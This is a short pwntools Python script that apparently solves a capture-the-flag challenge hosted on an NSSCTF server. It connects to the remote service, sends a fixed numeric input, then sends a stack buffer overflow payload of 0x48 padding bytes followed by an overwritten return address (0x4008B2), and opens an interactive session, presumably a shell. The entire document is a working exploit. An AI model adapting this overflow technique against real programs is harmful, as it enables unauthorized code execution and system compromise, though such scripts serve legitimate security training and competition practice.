from pwn import *
from LibcSearcher import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node5.anna.nssctf.cn', '22455')

p.sendline(b'1956681178')

payload = flat(b'a' * (0x40 + 8), p64(0x4008B2))

p.sendline(payload)
p.interactive()